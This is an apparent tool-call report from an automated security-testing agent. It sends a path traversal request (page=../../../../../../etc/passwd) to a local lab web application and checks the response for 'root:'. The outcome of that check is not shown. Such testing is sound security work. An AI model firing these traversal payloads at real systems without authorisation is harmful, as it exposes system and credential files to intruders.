# Tool Call Report: do_http_request

## Basic Info

- **Tool**: do_http_request
- **Task**: 1-2-2
- **Identifier**: page_param_bypass_test_1
- **Call ID**: 3ELiaF5h3HQsP8kz2M9mantqAfB

## Parameters

### Raw AI Response

(not available - preset params mode)

### Parsed Parameters (YAML)

``````````yaml
https: auto
keyword: 'root:'
method: GET
query-params: page=../../../../../../etc/passwd
redirect-times: 3
show-request: "yes"
timeout: 10
url: http://127.0.0.1:32794/index.php
``````````

## Execution Result

(empty)

## STDOUT

``````````
[info] mode: URL (GET http://127.0.0.1:32794/index.php)
[info] request packet (227 bytes):
GET /index.php?page=..%2F..%2F..%2F..%2F..%2F..%2Fetc%2Fpasswd HTTP/1.1
Host: 127.0.0.1:32794
User-Agent: Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/83.0.4103.116 Safari/537.36


[info] remote 127.0.0.1:32794 is open
[info] dns: 141ns, connect: 188.046µs, server: 1.163231ms, total: 1.702664ms
[info] response: HTTP/1.1 200 OK (body size: 9430)
[info] request packet [size:227] saved to /home/djx/yakit-projects/temp/http-request-2566905871.txt
[info] response packet [size:9610] saved to /home/djx/yakit-projects/temp/http-response-9750122.txt
[info] response packet too large (9610 bytes), skip inline printing, see pattern match results below and saved file
[info] searching keyword pattern: root:
``````````

## STDERR

(empty)
